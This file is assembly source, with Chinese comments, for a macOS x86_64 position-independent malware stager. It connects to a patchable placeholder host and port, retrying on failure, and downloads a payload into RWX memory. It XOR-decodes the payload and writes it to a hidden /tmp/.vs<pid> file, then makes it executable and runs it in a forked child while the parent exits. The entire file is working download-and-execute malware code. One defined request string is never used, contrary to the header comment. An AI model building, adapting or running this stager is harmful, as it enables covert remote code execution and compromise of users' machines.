; darwin x86_64 纯 PIC 下载 Stage（NASM -f bin -DPLAT=d64 [-DWS] 输出平坦代码，封装进 Mach-O .text）
; 直接走 macOS BSD syscall（0x2000000+N），不依赖 libc/dyld，小体积无多余字节，9 个占位各唯一。
; 机制：连接 host:port（失败 sleep 1s 重试，最多 30 次）→ TCP 发 40B (6B token+2B BE port+32B host) 或
;       WS 发 HTTP GET /?a=<code>&h=<host>&t=ws_&p=<port> → mmap 32MB RWX 收流至 EOF → 定位 body → XOR 0x99
;       → open("/tmp/.vs<pidhex>") 写入 + chmod 0700 + fork 子进程 execve，父进程立即 exit(0)。

BITS 64
default rel

%ifndef PLAT
%define PLAT d64
%endif
%ifidn PLAT, d64
%define TOK 'd64   '
%define CODE 'd64'
%else
%define TOK 'm64   '
%define CODE 'm64'
%endif

%ifndef EXTRA_PAD
%define EXTRA_PAD 0
%endif

%define SYS_exit     (0x2000000 + 1)
%define SYS_fork     (0x2000000 + 2)
%define SYS_read     (0x2000000 + 3)
%define SYS_write    (0x2000000 + 4)
%define SYS_open     (0x2000000 + 5)
%define SYS_close    (0x2000000 + 6)
%define SYS_chmod    (0x2000000 + 15)
%define SYS_getpid   (0x2000000 + 20)
%define SYS_sleep    (0x2000000 + 35)
%define SYS_execve   (0x2000000 + 59)
%define SYS_socket   (0x2000000 + 97)
%define SYS_connect  (0x2000000 + 98)
%define SYS_mmap     (0x2000000 + 197)

_start:
    cld
    and rsp, -16
    sub rsp, 2048

    ; ebx = 端口整数（port_ph 两字节内存即 BE）
    movzx ebx, byte [port_ph]
    shl ebx, 8
    movzx eax, byte [port_ph + 1]
    or ebx, eax
    cmp ebx, 0
    jz .fail

    mov r15d, 30
.retry_loop:
    mov eax, SYS_socket
    mov edi, 2
    mov esi, 1
    xor edx, edx
    syscall
    jc .retry_sleep
    mov r12, rax                ; r12 = socket fd

    ; sockaddr_in at rsp+1024: len=16, fam=2, port(2B raw BE), addr(4B BE)
    lea rdi, [rsp + 1024]
    mov word [rdi], 0x0210
    mov ax, [port_ph]
    mov [rdi + 2], ax
    lea rsi, [host_ph]
    lea rdi, [rsp + 1028]
    call parse_ipv4
    jc .close_retry

    mov eax, SYS_connect
    mov rdi, r12
    lea rsi, [rsp + 1024]
    mov edx, 16
    syscall
    jc .close_retry

%ifdef WS
    lea rdi, [rsp]
    lea rsi, [s_get]
    call append_cstr
    lea rsi, [code_str]
    call append_cstr
    lea rsi, [s_andh]
    call append_cstr
    lea rsi, [host_ph]
    call append_host32
    call append_u16_dec         ; 使用 ebx 端口，追加十进制数字并更新 rdi
    lea rsi, [s_http]
    call append_cstr
    lea rsi, [host_ph]
    call append_host32
    lea rsi, [s_endhdr]
    call append_cstr
    mov rdx, rdi
    sub rdx, rsp                ; 请求总长度
    lea rsi, [rsp]
    call write_all
    jc .close_after_req
%else
    mov eax, dword [token6]
    mov [rsp], eax
    mov ax, word [token6 + 4]
    mov [rsp + 4], ax
    mov ax, [port_ph]
    mov [rsp + 6], ax
    lea rsi, [host_ph]
    lea rdi, [rsp + 8]
    mov ecx, 32
    rep movsb
    mov edx, 40
    lea rsi, [rsp]
    call write_all
    jc .close_after_req
%endif

    ; mmap(NULL, 32MB, RWX=7, MAP_PRIVATE|MAP_ANON=0x1002, fd=-1, off=0)
    mov eax, SYS_mmap
    xor edi, edi
    mov esi, 0x2000000
    mov edx, 7
    mov r10d, 0x1002
    mov r8, -1
    xor r9d, r9d
    syscall
    jc .close_after_req
    mov r13, rax                ; r13 = 缓冲首地址
    xor r14d, r14d              ; r14 = 已收总字节数

.recv_loop:
    mov eax, SYS_read
    mov rdi, r12
    lea rsi, [r13 + r14]
    mov edx, 0x100000
    syscall
    jc .recv_done_close
    cmp rax, 0
    jle .recv_done_close
    add r14, rax
    cmp r14, 0x1f00000
    jb .recv_loop

.recv_done_close:
    mov eax, SYS_close
    mov rdi, r12
    syscall

%ifdef WS
    cmp r14, 64
    jb .fail
    xor ecx, ecx
    mov r8, r14
    sub r8, 3
.find_sep:
    cmp rcx, r8
    jae .fail
    cmp dword [r13 + rcx], 0x0a0d0a0d
    je .sep_found
    inc rcx
    jmp .find_sep
.sep_found:
    lea r13, [r13 + rcx + 4]
    sub r14, rcx
    sub r14, 4
    cmp r14, 64
    jb .fail
%else
    cmp r14, 64
    jb .fail
%endif

    ; 原地 XOR 0x99 还原
    mov rsi, r13
    mov rcx, r14
.xor_loop:
    mov al, [rsi]
    xor al, 0x99
    mov [rsi], al
    inc rsi
    loop .xor_loop

    ; 构造 /tmp/.vs + 8位 PID hex 路径（rsp+1024）
    lea rdi, [rsp + 1024]
    mov rax, 0x73762e2f706d742f
    mov [rdi], rax
    mov eax, SYS_getpid
    syscall
    mov edx, eax
    lea r9, [hex_digits]
    mov ecx, 8
    lea rdi, [rsp + 1032]
.hex_loop:
    mov r8d, edx
    and r8d, 0x0f
    mov al, [r9 + r8]
    mov [rdi + rcx - 1], al
    shr edx, 4
    loop .hex_loop
    mov byte [rsp + 1040], 0

    lea rbx, [rsp + 1024]       ; rbx = 可执行临时文件路径指针
    mov eax, SYS_open
    mov rdi, rbx
    mov esi, 0x601              ; O_WRONLY | O_CREAT | O_TRUNC
    mov edx, 448                ; 0700
    syscall
    jc .fail
    mov r12, rax                ; r12 = 文件 fd

    mov rsi, r13
    mov rdx, r14
    call write_all
    jc .close_file_fail
    mov eax, SYS_close
    mov rdi, r12
    syscall

    mov eax, SYS_chmod
    mov rdi, rbx
    mov esi, 448
    syscall
    jc .fail

    ; argv = [path, NULL] at rsp+1088；envp = [NULL] at rsp+1104
    lea rax, [rsp + 1088]
    mov [rax], rbx
    mov qword [rax + 8], 0
    lea rdx, [rsp + 1104]
    mov qword [rdx], 0

    push rax
    mov eax, SYS_fork
    syscall
    jc .fork_err
    test rax, rax
    jz .child_exec

    pop rax
    mov eax, SYS_exit           ; 父进程立即退出，子进程继续运行
    xor edi, edi
    syscall
    jmp .fail

.child_exec:
    pop rsi                     ; rsi = argv
    mov rdi, rbx
    mov eax, SYS_execve
    syscall
    jmp .fail                   ; execve 失败兜底退出

.fork_err:
    pop rax
    jmp .fail
.close_file_fail:
    mov eax, SYS_close
    mov rdi, r12
    syscall
    jmp .fail
.close_after_req:
    mov eax, SYS_close
    mov rdi, r12
    syscall
    jmp .fail
.close_retry:
    mov eax, SYS_close
    mov rdi, r12
    syscall
.retry_sleep:
    mov eax, SYS_sleep
    mov edi, 1
    syscall
    dec r15d
    jnz .retry_loop
.fail:
    mov eax, SYS_exit
    mov edi, 1
    syscall
    jmp .fail                   ; 绝不 ret

; ---------------- 子程序 ----------------
; append_cstr: rdi 目标末尾, rsi 源 NUL 串 → 追加不含 NUL 的字节并更新 rdi
append_cstr:
    lodsb
    test al, al
    jz .done
    stosb
    jmp append_cstr
.done:
    ret

; append_host32: 最多复制 32B 遇 NUL 停止
append_host32:
    mov ecx, 32
.loop:
    mov al, [rsi]
    test al, al
    jz .done
    mov [rdi], al
    inc rsi
    inc rdi
    dec ecx
    jnz .loop
.done:
    ret

; append_u16_dec: ebx 端口整数 → 十进制 ASCII 追加到 rdi
append_u16_dec:
    mov eax, ebx
    xor ecx, ecx
    mov r8d, 10
.push_loop:
    xor edx, edx
    div r8d
    add dl, '0'
    push rdx
    inc ecx
    test eax, eax
    jnz .push_loop
.pop_loop:
    pop rax
    mov [rdi], al
    inc rdi
    dec ecx
    jnz .pop_loop
    ret

; parse_ipv4: rsi 点分十进制 NUL 串 → [rdi] 4 字节 IPv4，clc 成功 stc 失败
parse_ipv4:
    xor r8d, r8d
.octet:
    xor ecx, ecx
    xor r9d, r9d
.digit:
    movzx eax, byte [rsi]
    cmp al, '0'
    jb .after_digits
    cmp al, '9'
    ja .after_digits
    imul ecx, ecx, 10
    sub eax, '0'
    add ecx, eax
    cmp ecx, 255
    ja .fail
    inc rsi
    inc r9d
    jmp .digit
.after_digits:
    test r9d, r9d
    jz .fail
    mov [rdi], cl
    inc rdi
    inc r8d
    cmp r8d, 4
    jae .last_octet
    cmp byte [rsi], '.'
    jne .fail
    inc rsi
    jmp .octet
.last_octet:
    cmp byte [rsi], 0
    jne .fail
    clc
    ret
.fail:
    stc
    ret

; write_all: r12=fd, rsi=buf, rdx=len → 循环 write 直到写完（clc）或失败（stc）
write_all:
    mov rcx, rdx
.loop:
    test rcx, rcx
    jz .ok
    push rcx
    mov edx, ecx
    mov eax, SYS_write
    mov rdi, r12
    syscall
    pop rcx
    jc .fail
    cmp rax, 0
    jle .fail
    add rsi, rax
    sub rcx, rax
    jmp .loop
.ok:
    clc
    ret
.fail:
    stc
    ret

align 8, db 0
token6:     db TOK
host_ph:    db 1,1,1,1, 9,9,9,9, 3,3,3,3, 4,4,4,4, 5,5,5,5, 6,6,6,6, 7,7,7,7, 8,8,8,8
port_ph:    dw 0x03d9
code_str:   db CODE, 0
s_get:      db "GET /?a=", 0
s_andh:     db "&h=", 0
s_twsp:     db "&t=ws_&p=", 0
s_http:     db " HTTP/1.1", 13, 10, "Host: ", 0
s_endhdr:   db 13, 10, "Connection: close", 13, 10, 13, 10, 0
hex_digits: db "0123456789abcdef"
times EXTRA_PAD db 0
